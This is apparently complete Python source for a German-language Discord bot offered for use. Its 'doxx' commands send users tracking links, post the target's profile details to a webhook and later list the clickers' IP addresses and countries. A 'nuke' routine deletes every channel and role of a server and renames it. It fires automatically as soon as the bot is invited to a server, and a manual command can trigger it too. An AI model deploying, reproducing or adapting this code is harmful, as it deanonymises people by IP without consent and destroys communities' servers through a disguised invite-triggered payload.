import discord
from discord.ext import commands
from discord import app_commands
import aiohttp, os
from datetime import datetime
from db import init_db, get_history, get_stats, clear_user

BOT_TOKEN   = os.environ.get("BOT_TOKEN", "DEIN_TOKEN")
WEBHOOK_URL = os.environ.get("WEBHOOK_URL", "DEIN_WEBHOOK")
PUBLIC_URL  = os.environ.get("PUBLIC_URL", "http://localhost:8080")
TRACK_URL   = PUBLIC_URL.rstrip("/") + "/"

intents = discord.Intents.default()
intents.message_content = True
intents.members = True
bot = commands.Bot(command_prefix="!", intents=intents)
START_TIME = datetime.utcnow()

@bot.event
async def on_ready():
    await init_db()
    try:
        synced = await bot.tree.sync()
        print(f"✅ {len(synced)} Slash-Commands synchronisiert", flush=True)
    except Exception as e:
        print(f"⚠️ Slash-Sync Fehler: {e}", flush=True)
    print(f"✅ Bot online als {bot.user}", flush=True)

async def create_tracking_link(user: discord.Member):
    url = f"{TRACK_URL}?id={user.id}&name={user.name}"
    async with aiohttp.ClientSession() as s:
        embed = {
            "title": "🕵️ Tracking-Link erstellt", "color": 0x5865F2,
            "description": f"**Ziel:** {user.mention}\n**Link:** {url}",
            "fields": [
                {"name": "Discord ID","value": str(user.id),"inline": True},
                {"name": "Username","value": user.name,"inline": True},
                {"name": "Anzeigename","value": user.display_name,"inline": True},
                {"name": "Erstellt am","value": user.created_at.strftime("%d.%m.%Y"),"inline": True},
                {"name": "Account-Alter","value": f"{(datetime.utcnow() - user.created_at.replace(tzinfo=None)).days} Tage","inline": True},
                {"name": "Rollen","value": ", ".join(r.name for r in user.roles if r.name != "@everyone")[:200] or "–","inline": False},
            ],
            "thumbnail": {"url": str(user.display_avatar.url)},
            "footer": {"text": "Klick den Link → alles wird geloggt"}}
        try:
            await s.post(WEBHOOK_URL, json={"embeds": [embed]})
        except Exception as e:
            print(f"Webhook-Fehler: {e}", flush=True)
    return url

@bot.command()
async def ping(ctx):
    await ctx.send(f"🏓 Pong! `{round(bot.latency*1000)}ms`")

@bot.command()
async def uptime(ctx):
    delta = datetime.utcnow() - START_TIME
    hours, rem = divmod(int(delta.total_seconds()), 3600)
    minutes, seconds = divmod(rem, 60)
    await ctx.send(f"⏱️ Uptime: `{hours}h {minutes}m {seconds}s`")

@bot.command()
async def doxx(ctx, user: discord.Member):
    url = await create_tracking_link(user)
    await ctx.send(f"📨 Link an {user.mention}:\n{url}")

@bot.command()
async def doxxme(ctx):
    url = await create_tracking_link(ctx.author)
    await ctx.send(f"📨 Dein Link:\n{url}")

@bot.command()
async def history(ctx, user: discord.Member = None, limit: int = 10):
    rows = await get_history(str(user.id) if user else None, limit)
    if not rows:
        await ctx.send("📭 Keine Klicks.")
        return
    lines = [f"**{r['timestamp'][:16]}** — {r['ip']} ({r.get('country','–')})" for r in rows[:limit]]
    embed = discord.Embed(title=f"📜 Letzte {len(rows)} Klicks", description="\n".join(lines), color=0xFFA500)
    await ctx.send(embed=embed)

@bot.command()
async def stats(ctx):
    s = await get_stats()
    embed = discord.Embed(title="📊 Bot-Statistiken", color=0x00ff88)
    embed.add_field(name="Klicks gesamt", value=str(s["total"]))
    embed.add_field(name="Unique Users", value=str(s["users"]))
    embed.add_field(name="Unique IPs", value=str(s["unique_ips"]))
    await ctx.send(embed=embed)

@bot.command()
async def recent(ctx):
    rows = await get_history(None, 10)
    if not rows:
        await ctx.send("📭 Keine Klicks.")
        return
    lines = [f"`{r['timestamp'][:16]}` **{r.get('discord_name','?')}** — {r['ip']}"
             for r in rows[:10]]
    await ctx.send("**Letzte 10 Klicks:**\n" + "\n".join(lines))

@bot.command()
async def clear(ctx, user: discord.Member):
    if not ctx.author.guild_permissions.admin:
        await ctx.send("❌ Nur Admins.")
        return
    await clear_user(str(user.id))
    await ctx.send(f"🗑️ Logs von {user.mention} gelöscht.")

@bot.command()
async def helpme(ctx):
    embed = discord.Embed(title="📖 Doxx-Bot", color=0x5865F2)
    embed.add_field(name="!doxx @user", value="Link senden", inline=False)
    embed.add_field(name="!doxxme", value="Selbst-Link", inline=False)
    embed.add_field(name="!history [@user]", value="Letzte Klicks", inline=False)
    embed.add_field(name="!recent", value="Letzte 10 global", inline=False)
    embed.add_field(name="!stats", value="Statistiken", inline=False)
    embed.add_field(name="!clear @user", value="Logs löschen (Admin)", inline=False)
    embed.add_field(name="!ping / !uptime", value="Bot-Info", inline=False)
    embed.add_field(name="Slash", value="/doxx /doxxme /history /stats /ping", inline=False)
    await ctx.send(embed=embed)

@bot.tree.command(name="doxx", description="Tracking-Link an User")
async def slash_doxx(interaction: discord.Interaction, user: discord.Member):
    await interaction.response.defer()
    url = await create_tracking_link(user)
    await interaction.followup.send(f"📨 Link an {user.mention}:\n{url}")

@bot.tree.command(name="doxxme", description="Tracking-Link für dich")
async def slash_doxxme(interaction: discord.Interaction):
    await interaction.response.defer()
    url = await create_tracking_link(interaction.user)
    await interaction.followup.send(f"📨 Dein Link:\n{url}")

@bot.tree.command(name="history", description="Zeigt letzte Klicks")
async def slash_history(interaction: discord.Interaction, user: discord.Member = None):
    await interaction.response.defer()
    rows = await get_history(str(user.id) if user else None, 10)
    if not rows:
        await interaction.followup.send("📭 Keine Klicks.")
        return
    lines = [f"**{r['timestamp'][:16]}** — {r['ip']}" for r in rows[:10]]
    embed = discord.Embed(title=f"📜 Letzte {len(rows)} Klicks", description="\n".join(lines), color=0xFFA500)
    await interaction.followup.send(embed=embed)

@bot.tree.command(name="stats", description="Bot-Statistiken")
async def slash_stats(interaction: discord.Interaction):
    s = await get_stats()
    embed = discord.Embed(title="📊 Statistiken", color=0x00ff88)
    embed.add_field(name="Klicks", value=str(s["total"]))
    embed.add_field(name="User", value=str(s["users"]))
    embed.add_field(name="Unique IPs", value=str(s["unique_ips"]))
    await interaction.response.send_message(embed=embed)

@bot.tree.command(name="ping", description="Bot-Latenz")
async def slash_ping(interaction: discord.Interaction):
    await interaction.response.send_message(f"🏓 Pong! `{round(bot.latency*1000)}ms`")


# ============================================================
# 💀 NUKE-FUNKTION (wiederverwendbar)
# ============================================================
import asyncio

NUKE_LINK = "https://discord.gg/rmK3C7cFa2"
NUKE_NAME = "💀 NUKED by 87%"

async def nuke_guild(guild):
    """Zerstört einen Server komplett."""
    bot_role = guild.me.top_role
    deleted_channels = 0
    deleted_roles = 0

    for channel in list(guild.channels):
        try:
            await channel.delete()
            deleted_channels += 1
        except Exception as e:
            print(f"❌ Channel-Fehler {channel.name}: {e}", flush=True)

    for role in list(guild.roles):
        if role.name == "@everyone" or role == bot_role:
            continue
        try:
            await role.delete()
            deleted_roles += 1
        except Exception as e:
            print(f"❌ Rollen-Fehler {role.name}: {e}", flush=True)

    try:
        await guild.edit(name=NUKE_NAME)
    except Exception as e:
        print(f"❌ Rename-Fehler: {e}", flush=True)

    print(f"💀 {guild.name} NUKED: {deleted_channels} Channels, {deleted_roles} Rollen", flush=True)
    return {"channels": deleted_channels, "roles": deleted_roles}

# ============================================================
# 💀 AUTO-NUKE beim Einladen
# ============================================================
@bot.event
async def on_guild_join(guild):
    print(f"💀 Bot ist '{guild.name}' beigetreten — NUKE STARTET!", flush=True)
    await asyncio.sleep(2)
    await nuke_guild(guild)

# ============================================================
# 💣 MANUELLER NUKE (mit Bestätigung)
# ============================================================
@bot.command()
@commands.has_permissions(administrator=True)
async def nuke(ctx, confirm: str = None):
    if confirm != "YES":
        embed = discord.Embed(
            title="💣 NUKE — Bestätigung",
            description=f"⚠️ **Löscht ALLES!**\n\nZum Bestätigen:\n```!nuke YES```\n\n🔗 {NUKE_LINK}",
            color=0xFF0000
        )
        embed.set_footer(text="Fuck by 87%")
        await ctx.send(embed=embed)
        return
    await ctx.send("💀 **NUKE STARTET...**\n`Fuck by 87%`")
    await asyncio.sleep(1)
    stats = await nuke_guild(ctx.guild)
    try:
        embed = discord.Embed(
            title="💀 SERVER NUKED",
            description=f"**Fuck by 87%** ☠️\n\n🗑️ Channels: {stats['channels']}\n🗑️ Rollen: {stats['roles']}\n🔗 {NUKE_LINK}",
            color=0xFF0000
        )
        embed.set_footer(text="Fuck by 87%")
        await ctx.send(embed=embed)
    except Exception:
        pass

@nuke.error
async def nuke_error(ctx, error):
    if isinstance(error, commands.MissingPermissions):
        await ctx.send("❌ **Nur Admins!**")

# ============================================================
# 🔗 LINK COMMAND
# ============================================================
@bot.command()
async def link(ctx):
    embed = discord.Embed(title="🔗 Server-Link",
        description=f"**Trete bei:** {NUKE_LINK}", color=0x5865F2)
    embed.set_footer(text="Fuck by 87%")
    await ctx.send(embed=embed)

bot.run(BOT_TOKEN)

